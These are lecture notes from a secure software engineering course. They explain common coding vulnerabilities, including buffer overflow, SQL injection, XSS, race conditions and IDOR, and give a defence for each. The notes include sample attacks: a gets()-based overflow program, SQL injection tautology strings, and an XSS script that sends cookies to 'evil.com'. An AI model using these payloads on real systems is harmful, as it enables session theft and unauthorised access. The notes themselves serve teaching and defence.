---

tags:

- secure-software-engineering
- common-vulnerabilities
- buffer-overflow
- sql-injection
- xss
- race-condition
- memory-safety
---

# Common Coding Vulnerabilities

## Overview

Week 2's lecture dives deep into the most common coding vulnerabilities — things that appear daily in practice and are the root cause of most security incidents. Understanding these vulnerabilities from a technical perspective is the first and essential step to being able to defend against them. The slides categorize vulnerabilities into two major groups: (I) Background — foundational terminology and statistics, and (II) Common Vulnerabilities — technical analysis of each type. Primary reference sources: **CVE** (cve.mitre.org), **Exploit Database** (exploit-db.com), and **NVD** (nvd.nist.gov).

## Part I: Background — Foundations and Terminology

### Vulnerability Information Sources

- **CVE (Common Vulnerabilities and Exposures)**: A standardized database of known vulnerabilities, each entry with a unique identifier (e.g., CVE-2014-0160 = Heartbleed). Managed by MITRE.
- **NVD (National Vulnerability Database)**: NIST's database that integrates and extends CVE information, adding severity scores (CVSS).
- **Exploit Database**: A repository of public exploits, used for research and penetration testing.

> [!note] CVE Statistics Over Time The number of CVEs reported increases steadily each year, reflecting both an actual increase in vulnerabilities and improvements in detection and reporting. All types of vulnerabilities continue to appear year after year — this is not a solved problem.

### List of Common Vulnerabilities Covered in the Lecture

- Buffer Overflow
- Unvalidated Input (SQL Injection)
- Cross-Site Scripting (XSS)
- Race Conditions
- Dangling Pointer Vulnerability
- Broken Authentication and Session Management
- Insecure Direct Object References (IDOR)
- Access Control Problems
- Integer Overflow / Underflow
- Memory Safety issues

## Part II: Technical Analysis of Each Vulnerability

### 1. Buffer Overflow

#### Definition and Mechanism

A **buffer** is a region of the program's main memory allocated to store a specific variable, with **fixed boundaries**. Example: `char buff[10]` allocates exactly 10 bytes.

**Buffer overflow** occurs when data is written **beyond the left or right boundary** of the buffer. Example: `char buff[10]; buff[10] = 'a';` — valid indices are `0..9`, but `buff[10]` exceeds the boundary.

> [!warning] Important Language Note Buffer overflow **can occur in C/C++** but **is unlikely in Java/C#** because these languages have automatic runtime bounds checking. This is one of the main reasons Java/C# are considered safer in terms of memory safety.

#### Memory Layout of a Process (Linux 32-bit)

Understanding memory layout is fundamental to understanding why buffer overflow is dangerous:

```
High address (0xc0000000)
┌────────────────────────────┐
│        Kernel space        │ ← User code CANNOT access (Segfault if attempted)
├────────────────────────────┤
│    Stack (grows DOWN ↓)    │ ← Local variables, return addresses, stack frames
│         ...                │
├────────────────────────────┤
│  Memory Mapping Segment    │ ← File mappings, dynamic libraries (e.g., libc.so)
│         ...                │
├────────────────────────────┤
│    Heap (grows UP ↑)       │ ← Dynamic allocation (malloc/new)
├────────────────────────────┤
│       BSS Segment          │ ← Uninitialized static variables (filled with 0)
├────────────────────────────┤
│      Data Segment          │ ← Initialized static variables
├────────────────────────────┤
│  Text Segment (ELF)        │ ← Binary image of the process (/bin/gonzo)
└────────────────────────────┘
Low address (0x08048000)
```

> [!note] Stack Frame Each time a function is called, a new **stack frame** is pushed onto the stack containing: local variables, the **return address** (the address to return to after the function ends), and the previous frame pointer (FP). This is the most critical point for understanding buffer overflow attacks.

#### Consequences When Overflow Occurs

When overflow happens, what usually occurs is... **nothing** — and that's exactly what makes it dangerous. The program continues running but has **overwritten memory belonging to other variables** (heap overflow) or even **overwritten the return address on the stack** (stack overflow).

```c
// Example 1: Heap overflow
char *ptr = (char*) malloc(10);
ptr[10] = 'c'; // Writing to memory OUTSIDE the buffer but usually doesn't crash immediately!

// Example 2: Stack-based overflow via unsafe function
char buff[10] = {0};
strcpy(buff, "This String Will Overflow the Buffer"); // 36 chars > 10!
```

#### Buffer Overflow Attack — Real-World Attack

```c
#include <stdio.h>
#include <string.h>

int main(void) {
    char buff[15];
    int pass = 0;
    printf("\n Enter the password : \n");
    gets(buff);  // ← DANGEROUS: gets() doesn't check length!
    if (strcmp(buff, "thegeekstuff")) {
        printf("\n Wrong Password \n");
    } else {
        printf("\n Correct Password \n");
        pass = 1;
    }
    if (pass) {
        printf("\n Root privileges given to the user \n");
    }
    return 0;
}
```

Actual result:

```
$ ./example
Enter the password: hhhhhhhhhhhhhhhhhhhh   ← Wrong password, but...
Wrong Password
Root privileges given to the user           ← Still granted root privileges!
```

**Why?** Because the long string **overwrote the `pass` variable** (located right after `buff` on the stack). The value of `pass` was changed to non-zero → the condition `if (pass)` evaluates to true.

#### Code Injection Attack — Advanced Exploitation

A more sophisticated attack doesn't just overwrite variables but **injects and executes malicious code**:

1. **Inject malicious code**: Embed shellcode into the target process's memory through user input
2. **Overwrite return address**: Use buffer overflow to overwrite the **return address on the stack** with the address of the malicious code
3. **Execute**: When the function returns, the CPU jumps to the new address → malicious code runs

> [!example] NOP Sled Technique **Problem**: It's very difficult to calculate the exact starting address of malicious code in memory because the stack layout changes with each execution.
> 
> **Solution**: Use a **NOP sled** — insert a long sequence of NOP (No Operation, opcode 0x90) instructions before the malicious code. When the return address points to ANY location within the NOP region, the CPU will "slide" through all NOPs and reach the malicious code. The success rate increases significantly.

#### Buffer Overflow Prevention Measures

1. **Use type-safe languages**: Java, C#, Python — have automatic bounds checking
2. **Bounds checking**: Always check length before writing to a buffer (`strncpy` instead of `strcpy`, `fgets` instead of `gets`)
3. **Canary value**: Place a special value (canary) between local variables and the return address. Before the function returns, check if the canary is intact — if changed → overflow detected
4. **Address Space Layout Randomization (ASLR)**: Randomize memory addresses each execution, making it difficult for attackers to calculate specific addresses
5. **Non-executable stack (NX/DEP)**: Mark the stack region as non-executable

### 2. Memory Safety — Complete Classification

**Memory safety** is the state of being protected from bugs and security vulnerabilities when manipulating memory.

#### Access Errors

|Error|Description|
|---|---|
|**Buffer overflow**|Out-of-bound writes — writing beyond buffer boundaries|
|**Buffer over-read**|Out-of-bound reads — reading beyond boundaries (e.g., Heartbleed)|
|**Race condition**|Concurrent reads/writes to shared memory without synchronization|
|**Invalid page fault**|Accessing a pointer outside the virtual memory space|
|**Use after free**|Dereferencing a dangling pointer — pointing to already-freed memory|

#### Memory Leaks

|Error|Description|
|---|---|
|**Stack exhaustion**|Stack overflow, usually from infinite recursion|
|**Heap exhaustion**|Heap depleted due to not calling `free()` after use|
|**Double free**|Calling `free()` twice with the same address → heap corruption|
|**Invalid free**|Passing an invalid address to `free()` → heap corruption|
|**Mismatched free**|Using `delete` for memory allocated with `malloc`, or `free` for memory allocated with `new`|
|**Unwanted aliasing**|Multiple pointers pointing to the same memory region, leading to unexpected modification|

### 3. Integer Overflow and Underflow

#### Definition

**Integer overflow** occurs when the result of a computation **exceeds the maximum value** representable by the integer data type. For example, with a 32-bit signed `int`: the max value is `2,147,483,647 (INT_MAX)`. Adding 1 → the result becomes `-2,147,483,648 (INT_MIN)`.

```c
// Example "Another Kind of Overflow" from slides
// If size is a large value and overflows into a small/negative value
// then malloc will allocate a very small buffer → subsequent buffer overflow!
size_t size = large_value;
char *buf = malloc(size + 1); // If size = SIZE_MAX, then size+1 = 0!
```

> [!warning] Why is Integer Overflow Dangerous? Severity: **HIGH**. If the overflowed value is used as the **number of bytes to allocate a buffer**, the buffer will be allocated with an extremely small size → creating an **immediate buffer overflow**. This is a classic vulnerability in size/length handling functions.

#### Operators That Can Cause Integer Overflow

Operators that CAN cause overflow: `+`, `-`, `*`, `/`, `%`, `++`, `--`, `+=`, `-=`, `*=`, `/=`, `%=`, `<<=`, `<<=`, unary `-`.

Operators that CANNOT cause overflow: `>>`, `&`, `|`, `^`, `~`, `!`, `&&`, `||`, `<`, `>`, `<=`, `>=`, `==`, `!=`, `?:`, `=`, `>>=`, `^=`, `&=`, `|=`, unary `+`.

### 4. Dangling Pointer

#### Definition

A **dangling pointer** is a pointer that points to a memory region that has been **freed** or **is no longer valid**. Also known as a **use-after-free** vulnerability.

```c
// Classic dangling pointer example
int *p = malloc(sizeof(int));
*p = 42;
free(p);        // Memory is freed
*p = 100;       // UNDEFINED BEHAVIOR! p is a dangling pointer
// This memory region may have been reallocated for another purpose
// → overwrites other data, or can be controlled by an attacker
```

#### Why Are Dangling Pointers Dangerous?

After `free()`, that memory region can be **reallocated** for other purposes (heap reuse). If an attacker can control the content written to the reallocated memory, and the program continues using the dangling pointer to read/write → **the attacker controls the execution flow**.

Real-world CVEs related to use-after-free are very common in browsers (Chrome, Firefox), the Linux kernel...

### 5. Unvalidated Input: SQL Injection

#### Attack Mechanism

**SQL injection** occurs when user input is **concatenated directly** into an SQL query without sanitization, allowing an attacker to **alter the structure of the original query** into a different query with a different purpose.

**Normal query:**

```sql
SELECT * FROM db_user 
WHERE username='<USERNAME>' AND password='<PASSWORD>';
```

**Basic attack** — Attacker knows a valid username (e.g., `Zac`) and enters the password:

```
password: ' OR '0'='0
```

The query becomes:

```sql
SELECT * FROM db_user 
WHERE (username='Zac') AND (password='' OR '0'='0');
-- '0'='0' is always TRUE → password check is bypassed!
```

**Advanced attack** — No need to know the username, enter both:

```
username: ' OR '0'='0
password: ' OR '0'='0
```

The query becomes:

```sql
SELECT * FROM db_user 
WHERE username='' OR '0'='0' AND password='' OR '0'='0';
-- Returns ALL users in the database!
```

> [!example] Case Study: TalkTalk (2015) From October 15-21, 2015, hackers used SQL injection to steal data from **156,959 customers** (names, addresses, dates of birth, phone numbers, emails) and banking information from **15,656 customers**. TalkTalk was fined £400,000 — a record fine in the UK at the time.

#### SQL Injection Prevention Measures

1. **Prepared Statements / Parameterized Queries** (**BEST PRACTICE**): Separate SQL structure from data. The database compiles SQL first, then binds user input as pure data — input is never interpreted as code.
2. **ORM (Object-Relational Mapping)**: Hibernate, Entity Framework... automatically use prepared statements
3. **Input Validation**: Check input format at the "entry gate" before reaching the database
4. **Least Privilege**: Database accounts should have only minimal necessary permissions (e.g., only SELECT, no DROP/DELETE)
5. **Stored Procedures** (with parameterization): Safe if using parameterized queries, but still vulnerable if using dynamic SQL inside

### 6. Cross-Site Scripting (XSS)

#### Attack Mechanism

**XSS (Cross-Site Scripting)** occurs when a website reflects user input back into HTML without escaping, allowing an attacker to **inject malicious scripts** that execute in the victim's browser.

**Scenario:**

- The website retrieves the latest comment from the database and displays it directly in HTML:

```python
# Website code (vulnerable to XSS):
print "<html>"
print "Latest comment:"
print database.latestComment  # Not escaped!
print "</html>"
```

- Attacker submits a comment containing a script:

```html
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
```

- Resulting HTML:

```html
<html>
Latest comment:
<script>document.location='http://evil.com/steal?cookie='+document.cookie</script>
</html>
```

- Victim loads the page → browser executes the script → **cookie is stolen** → attacker hijacks the victim's session

#### Types of XSS

- **Stored XSS (Persistent)**: Script is stored in the database and served to all users viewing that page (example above)
- **Reflected XSS**: Script is embedded in the URL and only affects users who click the malicious URL
- **DOM-based XSS**: Occurs purely on the client side, without going through the server

#### XSS Prevention Measures

1. **HTML Entity Encoding** (BEST PRACTICE): Convert special characters to HTML entities: `<` → `&lt;`, `>` → `&gt;`, `"` → `&quot;`... The browser will display literal text instead of executing code.
2. **Input Validation and Sanitization**: Remove/reject dangerous characters
3. **Content Security Policy (CSP)**: HTTP header restricting which script sources are allowed to load

> [!warning] Order Matters: Sanitize BEFORE Validate According to CERT rule IDS11-J: **sanitization and normalization must be completed BEFORE** performing validation. Example: if you blacklist `<script>` but normalize afterward (removing Unicode), an attacker could use `<scr​Ωipt>` to bypass the blacklist — after removing `Ω` it becomes `<script>` but validation has already passed.

### 7. Race Condition

#### Definition

A **race condition** is an undesirable situation that occurs when two or more threads/processes simultaneously try to access and modify a **shared resource**, and the final result depends on the **non-deterministic execution order** (timing) of these operations.

#### Illustrative Example: count++

Two threads both execute `count++` (assuming `count` starts at 0):

Each `count++` is actually **3 steps** at the machine code level:

1. **LOAD**: Read the value of `count` from memory into a register
2. **ADD**: Add 1 to the register
3. **STORE**: Write the new value from the register back to memory

**Ideal scenario** (expected):

```
Thread1: LOAD(0) → ADD(1) → STORE(1)
Thread2:                              LOAD(1) → ADD(1) → STORE(2)
Result: count = 2 ✓
```

**Race condition scenario** (can happen):

```
Thread1: LOAD(0) → ADD(1) → (preempted)
Thread2:           LOAD(0) → ADD(1) → STORE(1)
Thread1:                               STORE(1)  ← Overwrites Thread2's result!
Result: count = 1 ✗ (lost 1 increment!)
```

> [!note] Why is count++ Not Atomic? Although it looks like a single instruction, `count++` in C/Java is **not an atomic operation**. The CPU must read-compute-write in 3 separate steps. Any thread can be preempted (suspended) between these steps.

#### Real-World Application: Bank Account Withdrawal

If two threads simultaneously call `withdraw(100)` on an account with $100:

- Thread 1 reads balance = 100, checks 100 >= 100 → OK
- Thread 2 reads balance = 100, checks 100 >= 100 → OK (not yet updated!)
- Thread 1 subtracts: balance = 0
- Thread 2 subtracts: balance = -100 ← **Negative withdrawal!**

#### Race Condition Prevention Measures

1. **Synchronization**: Use `synchronized` (Java), `mutex`/`lock` (C++) to ensure only one thread accesses the shared resource at a time
2. **Atomic Operations**: Use `AtomicInteger`, `AtomicLong` (Java) or `std::atomic` (C++) — atomic operations cannot be interrupted mid-way
3. **Immutability**: Design shared data as immutable — cannot be modified → no race condition
4. **Thread-local storage**: Each thread has its own copy of data → no sharing → no race
5. **Testing**: Use race detector tools (ThreadSanitizer), stress testing with many concurrent threads

### 8. Broken Authentication and Session Management

#### The Problem

Authentication and session management are two common attack points that are frequently implemented incorrectly:

**Example 1: Session/Token Leakage**

- Web app stores session token in URL (`?session=abc123`) or exposes it to JavaScript
- User clicks a link to a third-party site → token is leaked via the `Referer` header
- Or user shares a screenshot → token is leaked in the URL
- → Attacker uses that token to **hijack the session**

**Example 2: Missing Session Expiration**

- App issues a long-lived authentication token, doesn't require re-authentication for sensitive actions
- User loses their phone or laptop
- → Attacker opens the browser and **has full access without needing to log in again**

#### Prevention Measures

- Store session tokens in **HTTP-only cookies** (not accessible by JavaScript)
- Use **HTTPS** to prevent tokens from being sniffed on the network
- Set appropriate **session expiration**
- **Invalidate tokens** immediately upon logout
- Require **re-authentication** for sensitive operations (changing password, transferring money...)

### 9. Insecure Direct Object References (IDOR)

#### Definition

**IDOR** occurs when an application uses **user-supplied input directly to access objects** (files, database records, keys...) without checking the user's access rights.

#### Typical Example

Banking application URL: `https://bank.com/account?id=12345`

If an attacker changes `id=12345` to `id=12346`, and the server doesn't check whether the user has permission to view account 12346 → the attacker views someone else's account.

Similarly with file downloads: `https://app.com/download?file=report_john.pdf` → try `report_admin.pdf`

#### Prevention Measures

- Always check **authorization** (does the user have permission to access this object?) — not just authentication (is the user logged in?)
- Use **indirect reference maps**: map internal IDs → random external IDs for each user session
- **Principle of Least Privilege**: Users should only have rights to their own data

### 10. Access Control Problems

#### Overview

Access control is the mechanism that ensures users can only perform what they are permitted to. Access control flaws can lead to:

- **Privilege escalation**: Regular user becomes admin
- **Unauthorized data access**: Reading/modifying/deleting others' data
- **Bypass of security controls**: Circumventing security checks

> [!warning] Authentication ≠ Authorization **Authentication** = verifying identity ("Who are you?") **Authorization** = checking permissions ("What are you allowed to do?")
> 
> Many vulnerabilities occur when developers only check authentication (is the user logged in?) but forget to check authorization (does the user have permission to do this?).

## Overview Comparison of Vulnerabilities

|Vulnerability|Layer|Attacker Needs|Typical Consequence|
|---|---|---|---|
|Buffer Overflow|Memory / C code|Unchecked input|Remote code execution, privilege escalation|
|SQL Injection|Database|Form input, URL parameter|Data breach, authentication bypass|
|XSS|Browser / HTML|Form input, URL|Session hijacking, malware distribution|
|Race Condition|Concurrency|Concurrent access|Data corruption, financial fraud|
|Dangling Pointer|Memory / C code|Heap manipulation|Remote code execution|
|IDOR|Application logic|URL/parameter manipulation|Unauthorized data access|
|Auth/Session|Web session|Token theft, weak config|Account takeover|
|Integer Overflow|Memory / arithmetic|Carefully crafted large input|Buffer overflow chain|

## Exercises from the Slides

### Exercise 1: Buffer Overflow Demo

**Prompt:** Understand why the password program above grants root despite a wrong password.

> [!tip] Hint Draw the stack frame layout for the `main()` function. Place `buff[15]` and `int pass` on the stack. When input is too long, overflow bytes from `buff` will overwrite `pass`. Since `pass` is checked as non-zero (not equal to 1), any value written to it makes `if(pass)` evaluate to true.

### Exercise 2: SQL Injection

**Prompt:** Discuss SQL injection prevention methods.

> [!tip] Hint Prepared Statements are the best practice. When writing `SELECT * FROM users WHERE id = ?`, the database compiles the query first, then binds `?` with the user input value — that value is NEVER interpreted as SQL code, only as data.

### Exercise 3: Race Condition

**Prompt:** Discuss how to prevent or detect race conditions.

> [!tip] Hint For prevention: use synchronized blocks/methods in Java, mutex/lock in C++. For detection: use ThreadSanitizer (TSan), or stress testing with many concurrent threads. Think about the trade-off between thread safety and performance.

## Summary & Takeaways

- **Buffer overflow** remains the most dangerous and oldest vulnerability — occurs when C/C++ code doesn't check bounds. Can lead to remote code execution through stack smashing and code injection.
- **Memory layout** must be well understood: the stack contains return addresses — this is the primary target of buffer overflow attacks.
- **SQL injection** bypasses authentication by altering the query structure. **Prepared statements** are the standard defense.
- **XSS** injects scripts into the victim's browser. **HTML encoding** is the standard defense. The order **sanitize → validate** is mandatory.
- **Race conditions** occur when shared state is not properly synchronized. `count++` is NOT an atomic operation.
- **Dangling pointers** (use-after-free) are extremely dangerous — easily turned into remote code execution when an attacker controls heap reuse.
- ==The common characteristic of most vulnerabilities: they all relate to **missing input validation** or **missing boundary checks** (bounds, permissions, types).==
- **Defense-in-depth**: No single measure is perfect — multiple layers of defense combined are needed.

## Knowledge Links

- [[Defensive Coding C-C++]]
- [[Defensive Coding Java]]
- [[Memory Safety in C-C++]]
- [[SQL Injection Prevention]]
- [[XSS Prevention]]
- [[Race Conditions and Concurrency]]
- [[OWASP Top 10]]
- [[CVE and NVD Database]]
- [[Secure Software Engineering Process]]
- [[Security Testing Foundations]]
